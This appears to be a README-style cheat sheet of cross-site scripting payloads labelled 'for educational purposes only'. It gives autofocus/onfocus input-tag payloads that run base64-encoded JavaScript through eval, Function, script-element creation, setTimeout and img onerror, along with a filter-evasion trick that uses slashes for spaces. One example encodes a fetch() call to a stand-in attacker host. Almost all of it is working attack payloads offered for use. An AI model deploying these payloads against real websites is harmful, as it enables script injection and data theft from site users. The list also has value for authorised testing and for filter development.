<h1>Miscellaneous XSS Payloads - FOR EDUCATIONAL PURPOSES ONLY</h1>

<h2>Input Tags</h2>


```<input autofocus onfocus="eval(atob(this.id))" id="BASE64-ENCODED-JAVASCRIPT">```

```<input autofocus onfocus="Function(atob(this.id))()" id="BASE64-ENCODED-JAVASCRIPT">```


[REPLACE SPACES WITH /]

Replacing spaces with / in HTML might work because most browser's have error recovery. These payloads work in Mozilla, but it depends on how the browser handles error recovery.

```<input/autofocus/onfocus="eval(atob(this.id))"/id="BASE64-ENCODED-JAVASCRIPT">```

```<input/autofocus/onfocus="Function(atob(this.id))()"/id="BASE64-ENCODED-JAVASCRIPT">```

[EXAMPLE]

<b>fetch('http://myfakeattackerserver-do-not-interact-with-this-website.com')</b>

```<input/autofocus/onfocus="eval(atob(this.id))"/id="ZmV0Y2goJ2h0dHA6Ly9teWZha2VhdHRhY2tlcnNlcnZlci1kby1ub3QtaW50ZXJhY3Qtd2l0aC10aGlzLXdlYnNpdGUuY29tJyk">```

```<input/autofocus/onfocus="Function(atob(this.id))()"/id="ZmV0Y2goJ2h0dHA6Ly9teWZha2VhdHRhY2tlcnNlcnZlci1kby1ub3QtaW50ZXJhY3Qtd2l0aC10aGlzLXdlYnNpdGUuY29tJyk">```

<h2>script Element Creation</h2>

```<input/autofocus/onfocus="s=document.createElement('script');s.textContent=atob(this.id);document.body.appendChild(s)"/id="BASE64_ENCODED_JAVASCRIPT">```

<h2>setTimeout AND setInterval - DANGEROUS AND LOUD</h2>

Using setTimeout and setInterval both work, but they cause endless execution of the javascript (tested on Firefox), so they should only be used when everything else is blocked. What I mean by endless exeuction is if you used these payloads to alert(1) then the browser would alert(1) endlessly

```<input/autofocus/onfocus="setInterval(atob(this.id))"/id="BASE64-ENCODED-JAVASCRIPT">```

```<input/autofocus/onfocus="setTimeout(atob(this.id))"/id="BASE64-ENCODED-JAVASCRIPT">```

<h2>img Element Creation - DANGEROUS AND LOUD</h2>

Creating an image element also causes endless execution (tested on Firefox), but it's worth a shot if nothing else is working.

```<input/autofocus/onfocus="x=document.createElement('img');x.setAttribute('onerror','alert(1)');x.src='x'">```
